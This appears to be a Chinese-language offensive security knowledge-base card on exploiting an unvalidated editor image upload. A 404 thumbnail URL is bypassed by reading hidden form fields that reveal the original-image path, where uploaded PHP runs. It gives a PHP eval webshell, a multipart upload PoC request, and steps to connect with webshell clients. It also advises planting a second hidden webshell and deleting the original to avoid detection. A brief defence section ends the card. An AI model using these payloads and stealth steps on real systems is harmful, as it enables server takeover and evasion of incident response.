---
id: web-generic-file-upload-editor-thumbnail-404-original-path-hidden-field
title: 编辑器图片上传后缩略图 URL 404：查看框架源码从隐藏字段取原图目录 uploadfiles，访问原图路径 PHP 解析 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: editor-thumbnail-404-original-path-hidden-field
tags:
- web
- file-upload
- webshell
- php
- path-discovery
- editor
- thumbnail
- hidden-field
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V989
  verified_at: '2026-11-21T16:40:14+08:00'
  notes: 已对照原文与图 13-18 核对：上传 webshell 后缩略图地址 /admin/resizeimage/1545135216.php 返回 404（图14），右键查看框架源代码（图15）可见隐藏字段 photo=resizeimage/1545135216.php、path=uploadfiles/1545135216.php（图16），访问 /admin/uploadfiles/1545135216.php?=phpinfo(); 执行 PHP（图17），蚁剑连接成功（图18），与卡内 PoC 完全一致。dedup 其余为不同路径发现/编辑器参数卡，判非重复。通用手法无受影响版本，set-versions --clear。未在真实目标复测。
url: /docs/web/generic/file-upload/web-generic-file-upload-editor-thumbnail-404-original-path-hidden-field/
draft: false
kb_aliases:
- 上传成功但访问 404
- 缩略图 404 原图路径
- 编辑器上传双目录
- resizeimage uploadfiles
- 查看框架源代码找上传路径
- 隐藏字段 path 泄露上传路径
---

## 一句话结论

后台编辑器上传图片未校验后缀/内容，上传 PHP 木马成功，但按返回的图片地址访问 404——因为该地址指向缩略图目录（如 `/admin/resizeimage/`），PHP 无法被处理成缩略图；查看编辑器上传页面的框架源码/隐藏表单字段，能找到原图存储目录（如 `/admin/uploadfiles/`），访问原图路径时 PHP 直接被解析，getshell。

## 原理

- **双目录存储**：很多编辑器/新闻发布系统的图片上传会同时维护「原图目录」和「缩略图目录」：原图落到 `uploadfiles/`，缩略图处理器把原图缩放后放到 `resizeimage/`。前端「查看图片」链接常指向缩略图。
- **404 不等于上传失败**：上传操作先保存原图，再调用缩略图生成；生成器只处理图片格式，遇到 `.php` 等非图片后缀/内容时失败或跳过，缩略图目录中就没有对应文件，于是缩略图 URL 返回 404，而原图文件其实已经落盘。
- **真实路径由页面自身给出**：上传成功后的编辑表单/页面里通常有 `photo`、`path` 等隐藏字段或 JS 变量，分别保存缩略图相对路径与原图相对路径（本例隐藏字段 `photo=resizeimage/1545135216.php`、`path=uploadfiles/1545135216.php`）；通过浏览器右键「查看框架源代码」即可看到，无需猜测目录。
- **原图目录可执行**：原图目录同样位于 Web 根、由 Web 服务器按扩展名映射到 PHP 解析器，所以访问 `uploadfiles/xxx.php` 会执行其中的 PHP 代码；缩略图目录只被当作图片服务，才表现为 404。
- **为什么成立**：上传点缺少扩展名/内容校验是前提；路径泄露来自应用自己的表单字段；404 只是缩略图生成失败的副产物，掩盖了「文件已落地且可执行」的事实。

## 触发条件

- 后台编辑器/内容发布功能存在图片上传，且未校验扩展名或文件内容（可直接传 `.php`）。
- 上传实现采用原图与缩略图分开存储，页面返回/表单中使用缩略图路径。
- 原图目录位于 Web 可访问路径下，且服务器对 `.php` 按脚本解析。
- 攻击者能进入后台或拿到上传接口（本例经 SQL 注入拿到管理员账号登录后台）。

## 利用步骤

1. 在编辑器图片上传处上传 PHP 木马（如 `<?php @eval($_POST['x']);?>`），后缀直接写 `.php`。
2. 上传成功后按页面显示的图片地址访问，若 404，不要判定失败。
3. 在浏览器中对上传 iframe/编辑器框架右键「查看框架源代码」（或直接查看上传页 HTML/JS），找隐藏字段或 JS 变量中的 `path`/`photo`/`src` 等路径值。
4. 用其中指向原图目录的路径（如 `/admin/uploadfiles/<name>.php`）构造 URL 访问，确认 PHP 执行（如 `?=phpinfo();`）。
5. 用蚁剑/冰蝎等客户端连接该 URL；随后可在隐蔽目录另写一个 webshell，再回后台删除最开始上传的木马，降低被发现概率。

## PoC

```text
# 1) 上传（后台编辑器图片上传，未校验后缀）
POST /admin/editor_upload.php HTTP/1.1
Content-Type: multipart/form-data; boundary=x

--x
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/png

<?php @eval($_POST['x']);?>
--x--

# 2) 页面返回缩略图地址（访问 404）：
#    /admin/resizeimage/1545135216.php  -> Not Found

# 3) 查看上传框架源码，隐藏字段泄露原图路径：
#    <input type="hidden" name="photo" value="resizeimage/1545135216.php" />
#    <input type="hidden" name="path"  value="uploadfiles/1545135216.php" />

# 4) 访问原图路径，PHP 执行：
GET /admin/uploadfiles/1545135216.php?=phpinfo(); HTTP/1.1
```

## 变体与关联

- **路径不由页面回显时**：可通过目录遍历/目录列表 + 时间戳比对定位刚上传的文件（见 `web-generic-file-upload-upload-path-discovery-traversal-timestamp`），本卡适用于应用自己通过隐藏字段/JS 给出原图路径的情况。
- **编辑器参数可控落盘目录**：部分编辑器 `d`/`subs` 等目录参数可穿越，能把文件落到更易访问/解析的目录（见 `web-generic-file-upload-editor-image-dir-param-traversal-upload`）。
- **图片马/二次渲染**：若上传点会二次渲染图片，需要把载荷写入渲染后仍保留的像素/数据块，或改用 `.user.ini`、`.htaccess` 等配置类文件（见 `web-generic-file-upload-image-render-payload-survival`）。
- **上传后隐藏与清理**：在隐蔽目录再写一份 webshell 并删除可见样本，是常见的驻留/反取证动作。

## 检测与防御

- 上传接口必须做扩展名白名单 + 文件内容/类型校验，并把上传目录配置为不可执行脚本。
- 缩略图处理失败时应删除已落盘的原图，避免「流程失败但文件留存」。
- 前端不要把原图存储路径放进隐藏字段/JS 暴露；上传目录应使用随机化、不可枚举的文件名并限制直接访问。
- 监控上传目录中新出现的脚本文件与被访问执行的情况。
